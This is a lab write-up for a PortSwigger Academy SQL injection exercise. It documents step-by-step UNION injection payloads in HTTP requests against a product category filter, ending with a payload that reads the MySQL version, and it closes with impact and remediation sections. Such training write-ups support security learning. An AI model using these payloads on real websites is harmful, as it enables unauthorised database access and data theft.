# Lab: SQL injection attack, querying the database type and version on MySQL and Microsoft
- **Lab Link:** [PortSwigger Academy](https://portswigger.net/web-security/learning-paths/sql-injection/sql-injection-examining-the-database-in-sql-injection-attacks/sql-injection/examining-the-database/lab-querying-database-version-mysql-microsoft)
- **Level:** Practitioner
- **Vulnerability:** SQL Injection (In-band / UNION Attack)
- **CWE:** [CWE-89: SQL Injection](https://cwe.mitre.org/data/definitions/89.html)
- **OWASP:** A03:2021 – Injection


---

## Lab Description
The application contains an SQL injection vulnerability in its product category filter. When a user selects a category, the backend executes an SQL query to retrieve items without validating input or using Parameterized Queries. The objective is to perform an SQL injection UNION attack to determine the database type and version.

---

## 1. Analysis
- **Vulnerable Parameter:** `category` (GET `/filter?category=...`)
- **Predicted Backend Query:**
  ```sql
  SELECT * FROM products WHERE category = 'Gifts' ...;
  ```
- **Detection:**
  - Sending a single quote (`'`) breaks the query syntax and triggers an HTTP `500 Internal Server Error`.
  - Appending a comment sequence (`'-- -`) neutralizes the remainder of the query and returns an HTTP `200 OK`, confirming that the input is concatenated directly into the SQL query without proper sanitization.

---

## 2. Exploitation

### Step 1: Breaking the query structure
- **Request:**
  ```http
  GET /filter?category=C' HTTP/2
  ```
- **Result:** The server returns `500 Internal Server Error`, confirming an unhandled SQL syntax error caused by the unbalanced single quote.

![Step 1](images/step1.png)

### Step 2: Neutralizing the query with SQL comments
- **Request:**
  ```http
  GET /filter?category=C'--+- HTTP/2
  ```
- **Result:** The server responds with `200 OK`. The comment characters successfully discarded the rest of the original query, confirming we have control over the SQL execution flow.

![Step 2](images/step2.png)

### Step 3: Injecting ORDER BY payloads to determine the number of columns
- **Payload:** `C'+ORDER+BY+1--+-` (incrementing 1, 2, 3, ...)
- **Injected Backend Query:**
  ```sql
  SELECT * FROM products WHERE category = 'C' ORDER BY 1 -- ' ...;
  ```
- **Request:**
  ```http
  GET /filter?category=C'+ORDER+BY+1--+- HTTP/2
  ```
- **Result:** The `ORDER BY` clause sorts results by the specified column index. Testing incrementally, payloads with `ORDER BY 1` and `ORDER BY 2` both returned `200 OK`. However, `ORDER BY 3` returned `500 Internal Server Error` (out of range). This confirms that the original query returns exactly **2 columns**.

![Step 3](images/step3.png)

### Step 4: Determining which column can contain string data
Since Step 3 confirmed that the original query returns 2 columns, we test each column with the string `'A'` (using a `NULL` value in the remaining column) to determine which column can be used to retrieve the database version.
- **Payload:** `C'+UNION+SELECT+'A',NULL--+-` and `C'+UNION+SELECT+NULL,'A'--+-`
- **Request:**
  ```http
  GET /filter?category=C'+UNION+SELECT+'A',NULL--+- HTTP/2
  GET /filter?category=C'+UNION+SELECT+NULL,'A'--+- HTTP/2
  ```
- **Result:** Both payloads cause the server to return `200 OK`, indicating that either column can be used to retrieve the database version.

![Step 4](images/step4.png)

### Step 5: Retrieving database version (Final Payload)
Step 4 confirmed that either column can hold string data. We inject the `@@version` global variable to query the database version (note that version querying syntax varies across different SQL dialects).
- **Payload:** `C'+UNION+SELECT+@@version,NULL--+-` 
- **Request:**
  ```http
  GET /filter?category=C'+UNION+SELECT+@@version,NULL--+- HTTP/2
  ```
- **Result:** The server responds with `200 OK` and reflects the database version in the response, solving the lab.
- **Extracted Information:** `8.0.42-0ubuntu0.20.04.1` (indicating MySQL 8 running on Ubuntu)

![Step 5](images/step5.png)

---

## 3. Impact
- **Backend Fingerprinting:** Revealing the exact database type and version (`MySQL 8.0.42 on Ubuntu`) helps an attacker identify the underlying software stack and search for known vulnerabilities or exploits affecting that specific release.
- **Data Exfiltration Risk:** Because query results are reflected directly on the page, an attacker can use this same UNION injection point to extract sensitive data (such as user credentials) from other tables in the database.

---

## 4. Remediation
- **Parameterized Queries (Prepared Statements):** Use parameterized queries instead of string concatenation to ensure user input is always treated strictly as literal data, never as executable SQL commands.
- **Input Validation:** Enforce an allow-list on the `category` parameter to accept only valid, pre-defined values before processing the query.
